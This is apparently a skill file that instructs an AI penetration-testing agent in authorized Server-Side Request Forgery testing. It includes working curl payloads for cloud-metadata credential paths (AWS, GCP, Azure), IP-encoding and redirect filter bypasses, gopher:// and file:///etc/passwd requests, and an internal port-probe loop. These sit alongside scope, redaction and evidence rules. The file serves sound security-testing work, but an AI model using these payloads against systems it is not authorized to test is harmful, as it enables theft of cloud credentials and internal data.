---
name: attack-ssrf
description: "Invoke this skill for authorized Server-Side Request Forgery testing: URL inputs, internal/cloud-metadata access, filter bypasses, blind callbacks via the operator dnslog platform, and bounded internal port checks. Produces baseline vs exploit traffic evidence and reports only reproduced impact under ARTEX evidence rules."
license: AGPL-3.0-only
compatibility: "ARTEX adapted from CyberStrike"
---

> **ARTEX adaptation notice.** Adapted from CyberStrike's skill `attack-ssrf`
> (`.cyberstrike/skill/attack-ssrf/SKILL.md`, upstream commit `3687711a904bc931c1bdd8fe50c456c1133db1fd`).
> Source: https://github.com/CyberStrikeus/CyberStrike (AGPL-3.0-only;
> Copyright (C) 2026 Cyberstrike <https://cyberstrike.io/>). Changes: frontmatter reduced to
> fields ARTEX parses; CyberStrike-only callback listener replaced with ARTEX's `dnslog` tool;
> ARTEX scope, evidence, coverage and bounded-test rules added. See `../ATTRIBUTION-cyberstrike.md`.
>
> **ARTEX operating rules (override the source where they conflict)**
> - Stay inside the task's authorized scope and declared targets. Route requests through the task's
>   recording proxy/egress controls; respect the noise profile, impact budget and approval gates.
> - A lead is not a finding. Report only reproduced impact, bound to real recorded traffic
>   (`traffic_refs` with `baseline` and `proof` roles) and verbatim `evidence_quotes`;
>   `prove_goal` fails closed without verified evidence.
> - Out-of-band testing uses only the operator-configured `dnslog` platform. If `dnslog` is
>   unavailable, disabled or fails, record the blocker, continue with in-band checks, and do not
>   substitute a public callback service.
> - Keep tests bounded and non-destructive. Do not dump cloud credentials beyond proving access,
>   do not port-scan broadly, and do not pivot into internal hosts outside the authorized scope.

# Server-Side Request Forgery (SSRF) — ARTEX adaptation

## Objective

Determine whether the server can be made to request an internal, metadata or unauthorized
external destination through a user-controlled URL/host input, and prove the impact with a
captured response (in-band) or an operator-configured DNSLog interaction (blind).

## Phase 1: Identify URL-accepting inputs

Look for:
- Webhook / callback URLs, avatar or image "fetch from URL", PDF/screenshot generators
- File import/export by URL, URL preview/unfurling, RSS/feed readers, link shorteners
- Proxy, redirect, translation, webhook-test, SSO metadata (SAML `metadata_url`, `jku`/`x5u`)
- Any parameter whose value looks like a URL or hostname in captured traffic (`traffic_search`
  with `body_contains` for `http://`, `https://`, `url=`, `host=`, etc.)

Record the candidate asset/endpoint with `insert_assets` / `record_fact` when useful.

## Phase 2: Basic SSRF probes and baseline

Start with a benign external URL you control or an operator-approved callback, then test internal
destinations. Always keep a baseline request with a harmless URL (e.g. a public page) for evidence.

```bash
# Baseline: harmless URL parameter, captured through the recording proxy
curl -s "https://TARGET/api/fetch?url=http://example.com/" -o /tmp/ssrf_baseline.json

# Candidate probe against loopback (in-band response is the strongest proof)
curl -s "https://TARGET/api/fetch?url=http://127.0.0.1:80/"
```

For blind SSRF, allocate a unique callback host with the `dnslog` tool instead of starting a
listener in the worker container (the sandbox cannot accept inbound internet traffic). Inject
`http://<allocated-dnslog-host>/<unique-path>` in the parameter, then poll the same `dnslog`
platform for DNS/HTTP interactions. A callback proves the server attempted the request; record it
as a fact (`record_fact`, source `tool_output`) with the interaction details and keep polling in
case the lookup is delayed.

## Phase 3: Cloud metadata (authorized targets only)

Use the minimal read that proves reachability and redact secrets in the report.

```bash
# AWS IMDSv1 (IMDSv2 requires a PUT token first; try only if v1 is blocked)
curl -s "https://TARGET/fetch?url=http://169.254.169.254/latest/meta-data/"
curl -s "https://TARGET/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"

# GCP (requires Metadata-Flavor: Google on the server side; test if the app forwards headers)
curl -s "https://TARGET/fetch?url=http://metadata.google.internal/computeMetadata/v1/"

# Azure
curl -s "https://TARGET/fetch?url=http://169.254.169.254/metadata/instance?api-version=2021-02-01"
```

If you obtain temporary credentials or sensitive instance metadata, quote only enough to prove
the impact (e.g. the role name or a redacted prefix), never paste full secrets into the report.

## Phase 4: Filter bypasses

Test mutations that keep the request in scope while changing how the URL parser resolves it:

```bash
# Decimal IP (127.0.0.1 = 2130706433)
curl -s "https://TARGET/fetch?url=http://2130706433/"
# Hex IP
curl -s "https://TARGET/fetch?url=http://0x7f000001/"
# IPv6 loopback
curl -s "https://TARGET/fetch?url=http://[::1]/"
# URL-encoded loopback
curl -s "https://TARGET/fetch?url=http://%31%32%37%2e%30%2e%30%2e%31/"
# Alternate DNS form that resolves to loopback (only if DNS is permitted in scope)
curl -s "https://TARGET/fetch?url=http://127.0.0.1.nip.io/"
# Redirect-based bypass: point the app at a URL that 302s to an internal target
curl -s "https://TARGET/fetch?url=http://REDIRECT_HOST/redirect?to=http://169.254.169.254/"
# Non-HTTP schemes (only if the URL parser/server supports them)
curl -s "https://TARGET/fetch?url=gopher://127.0.0.1:6379/_INFO"
curl -s "https://TARGET/fetch?url=file:///etc/passwd"
```

Use a redirect host or DNSLog host you are authorized to use. Do not create public redirectors
without operator approval.

## Phase 5: Bounded internal port probe

Only when the task scope permits internal probing, keep the list small and rate-limited. Prefer
testing a few high-value ports over a broad scan:

```bash
for port in 80 443 8080 3306 5432 6379; do
  code=$(curl -s -m 5 -o /dev/null -w "%{http_code}" "https://TARGET/fetch?url=http://127.0.0.1:$port/")
  echo "$port $code"
  sleep 0.2
done
```

A single reachable internal service with data is stronger evidence than a port-status table.
Respect the noise profile; stop if responses indicate rate limiting or service degradation.

## What constitutes a finding

| Finding | Severity | Proof |
|---------|----------|-------|
| Cloud metadata credentials or sensitive instance data returned | Critical | Response body showing metadata/credentials (redacted) |
| Internal network service data returned | High | Response body from an internal-only host/port |
| Local file read via `file://` or parser trick | Critical | File contents returned by the response |
| Protocol smuggling with demonstrated effect (e.g. `gopher://` reply data) | High | Response showing effect, not just timeout |
| Blind SSRF (DNSLog callback only) | Medium | DNSLog interaction correlated to the injected unique host, from the target |
| Timing-only SSRF | Medium (weak) | Reproducible timing delta with controls; corroborate with DNSLog where possible |

A single callback without impact is a lead; report it with honest severity. A failed request,
timeout or blocked egress is a negative result, not proof of SSRF.

## Evidence requirements (ARTEX)

1. **Baseline traffic**: parameter request with a harmless external URL, captured in the
   recording proxy (find its ID with `traffic_search`, inspect with `traffic_get`).
2. **Proof traffic**: the injected request and the target's response containing internal data
   or metadata (captured traffic), or for blind SSRF the DNSLog interaction recorded as a
   `tool_output` fact with the unique host, protocol, source IP and timestamp.
3. Call `report_finding` with `vulnclass: "ssrf"`, the reproduced impact, and `traffic_refs`
   (`baseline` / `proof` roles) for HTTP evidence. Add verbatim `evidence_quotes` from the bound
   proof response via `update_finding_report`; the server verifies them.
4. Call `record_coverage` with `risk_area: "ssrf"`, surface, actor and outcome (`reported`,
   `no_issue_found` with evidence ID, `ruled_out`, `not_applicable`, or `needs_follow_up`).

## Tools available in ARTEX

- `dnslog` — operator-configured callback allocation/polling for blind SSRF.
- `curl`, `webfetch` — send requests through the recording proxy (prefer captured traffic IDs
  for evidence).
- `traffic_search`, `traffic_get`, `traffic_blob`, `diff_identity` — find, inspect, compare.
- `record_fact`, `record_coverage`, `report_finding`, `bind_finding_traffic`,
  `update_finding_report`, `insert_assets`.

## References

- [PortSwigger: SSRF](https://portswigger.net/web-security/ssrf)
- [OWASP: Server-Side Request Forgery Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html)
- [OWASP WSTG: Testing for SSRF](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/19-Testing_for_Server-side_Request_Forgery)
